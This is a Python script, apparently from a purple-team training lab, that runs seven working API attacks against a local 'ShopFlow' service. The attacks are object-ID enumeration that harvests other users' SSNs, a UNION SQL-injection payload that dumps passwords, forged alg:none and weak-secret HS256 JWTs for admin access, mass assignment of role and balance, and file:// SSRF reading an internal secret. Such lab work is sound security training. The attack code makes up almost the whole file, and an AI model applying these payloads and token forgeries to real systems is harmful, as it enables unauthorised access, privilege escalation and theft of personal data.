#!/usr/bin/env python3
"""
Purple-Team lab -- offensive driver.

Runs the full attack chain against the LOCAL ShopFlow instance (127.0.0.1:8000
by default) and prints human-readable evidence for each finding. Python stdlib
only. All traffic stays on localhost; nothing external is touched.

Usage:
    python3 run_attacks.py            # target http://127.0.0.1:8000
    TARGET=http://127.0.0.1:8000 python3 run_attacks.py
"""

import base64
import json
import os
import urllib.request
import urllib.parse

TARGET = os.environ.get("TARGET", "http://127.0.0.1:8000")


def req(method, path, body=None, token=None):
    url = TARGET + path
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(url, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=5) as resp:
            return resp.status, json.loads(resp.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode())


def b64url(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(",", ":")).encode()).rstrip(b"=").decode()


def banner(num, owasp, title):
    print("\n" + "=" * 72)
    print(f"  ATTACK {num}  |  {owasp}  |  {title}")
    print("=" * 72)


def verdict(what, exploited):
    if exploited:
        print(f"[+] EXPLOITED: {what}")
    else:
        print(f"[-] BLOCKED:   {what} -- the API rejected the attack.")


def login(username, password):
    status, data = req("POST", "/api/login", {"username": username, "password": password})
    return data.get("token")


# --------------------------------------------------------------------------
def attack1_bola():
    banner(1, "API1:2023 BOLA / IDOR", "Reading another user's account object")
    token = login("bob", "bobby2024")
    print(f"[*] Logged in as 'bob' (low-privileged user id 2).")
    print(f"[*] Enumerating sequential object IDs /api/users/1..8 with bob's token...")
    BOB_ID = 2  # the attacker's own id; reading it is legitimate, don't count it
    harvested = 0
    for uid in range(1, 9):
        status, data = req("GET", f"/api/users/{uid}", token=token)
        if status == 200 and uid != BOB_ID:
            harvested += 1
            print(f"    GET /api/users/{uid} -> 200  "
                  f"username={data.get('username')!r} role={data.get('role')!r} "
                  f"ssn={data.get('ssn')!r} card_last4={data.get('card_last4')!r}")
        else:
            print(f"    GET /api/users/{uid} -> {status}")
    print(f"[*] bob received {harvested} full records belonging to other users.")
    verdict(f"BOLA: harvested {harvested} other users' records", harvested > 0)


def attack2_excessive_data():
    banner(2, "API3:2023 Excessive Data Exposure", "Sensitive fields leaked in response")
    token = login("bob", "bobby2024")
    status, data = req("GET", "/api/users/1", token=token)
    leaked = [k for k in ("password", "ssn", "card_last4") if k in data]
    print(f"[*] GET /api/users/1 -> HTTP {status}")
    if leaked:
        print(f"      password={data.get('password')!r}  ssn={data.get('ssn')!r}")
    verdict(f"sensitive fields leaked: {leaked}", bool(leaked))


def attack3_sqli():
    banner(3, "API8:2023 Injection (SQLi)", "UNION-based data exfiltration via ?search=")
    # Break out of the LIKE clause and UNION the users table (incl. passwords)
    payload = "x%' UNION SELECT id, username, password, 0 FROM users --"
    path = "/api/products?search=" + urllib.parse.quote(payload)
    status, data = req("GET", path)
    print(f"[*] Injected payload: {payload}")
    print(f"[*] Server-side SQL: {data.get('query', '(parameterized - not exposed)')}")
    rows = data.get("results", [])
    print(f"[*] HTTP {status}, rows returned: {len(rows)}")
    # Real product search for 'Mouse' returns 1 row; UNION injection returns the
    # user table (4 rows) -> >1 row means the injection broke out of the query.
    exploited = len(rows) > 1
    for row in rows:
        print(f"      id={row['id']} name={row['name']!r} category={row['category']!r}")
    verdict("credentials exfiltrated via the search field", exploited)


def attack4_broken_auth_jwt():
    banner(4, "API2:2023 Broken Authentication", "Forged JWT via alg:none -> privilege escalation")
    # Craft a token with alg:none claiming admin, no signature needed.
    header = {"alg": "none", "typ": "JWT"}
    payload = {"sub": 999, "username": "attacker", "role": "admin"}
    forged = f"{b64url(header)}.{b64url(payload)}."
    print(f"[*] Forged unsigned token claiming role=admin:")
    print(f"      {forged}")
    status, data = req("GET", "/api/admin/users", token=forged)
    print(f"[*] GET /api/admin/users with forged token -> HTTP {status}")
    if status == 200:
        for u in data.get("users", []):
            print(f"      {u['id']:>2} {u['username']:<8} {u['role']:<6} balance={u['balance']}")
    verdict("admin endpoint reached with an unsigned (alg:none) token", status == 200)


def attack5_bfla():
    banner(5, "API5:2023 Broken Function Level Auth", "Low-priv user reaching admin function")
    # Even without alg:none, the HS256 secret is 'secret' -- forge a signed admin token.
    import hmac, hashlib
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"sub": 2, "username": "bob", "role": "admin"}  # bob escalates to admin
    h, p = b64url(header), b64url(payload)
    sig = base64.urlsafe_b64encode(
        hmac.new(b"secret", f"{h}.{p}".encode(), hashlib.sha256).digest()
    ).rstrip(b"=").decode()
    token = f"{h}.{p}.{sig}"
    print(f"[*] Signed a valid HS256 token with the guessed secret 'secret', role escalated to admin.")
    status, data = req("GET", "/api/admin/users", token=token)
    print(f"[*] GET /api/admin/users -> HTTP {status}")
    verdict("admin access via token signed with the guessed secret 'secret'", status == 200)


def attack6_mass_assignment():
    banner(6, "API3:2023 Mass Assignment", "Self-promotion to admin + balance tampering")
    token = login("carol", "qwerty")
    print("[*] Logged in as 'carol' (user id 3, role=user, balance=0).")
    print("[*] Sending PUT /api/users/3 with extra fields role=admin, balance=1000000 ...")
    status, data = req("PUT", "/api/users/3",
                       {"email": "carol@shopflow.io", "role": "admin", "balance": 1000000},
                       token=token)
    written = data.get("fields") or data.get("updated_fields") or []
    updated = data.get("updated", {})
    exploited = "role" in written or "balance" in written or updated.get("role") == "admin"
    print(f"    HTTP {status}, fields written: {written}, rejected: {data.get('rejected_fields', [])}")
    if updated:
        print(f"    now: role={updated.get('role')!r} balance={updated.get('balance')}")
    verdict("set privileged fields (role/balance) via mass assignment", exploited)


def attack7_ssrf():
    banner(7, "API7:2023 SSRF", "Server coerced into reading an internal resource")
    # file:// scheme -> the server reads a local 'internal' secret it should never expose.
    internal = "file://" + os.path.abspath(
        os.path.join(os.path.dirname(__file__), "..", "vulnerable-api", "internal_secret.txt"))
    path = "/api/fetch?url=" + urllib.parse.quote(internal)
    status, data = req("GET", path)
    print(f"[*] Asked the API to fetch: {internal}")
    print(f"[*] GET /api/fetch -> HTTP {status}")
    body = data.get("body")
    exploited = status == 200 and bool(body)
    print(f"      server response: {(body or data.get('error'))!r}")
    verdict("server coerced into reading an internal resource", exploited)


if __name__ == "__main__":
    print(f"Target: {TARGET}")
    attack1_bola()
    attack2_excessive_data()
    attack3_sqli()
    attack4_broken_auth_jwt()
    attack5_bfla()
    attack6_mass_assignment()
    attack7_ssrf()
    print("\n" + "=" * 72)
    print("  Attack chain complete. Check shopflow_access.log for the blue-team view.")
    print("=" * 72)
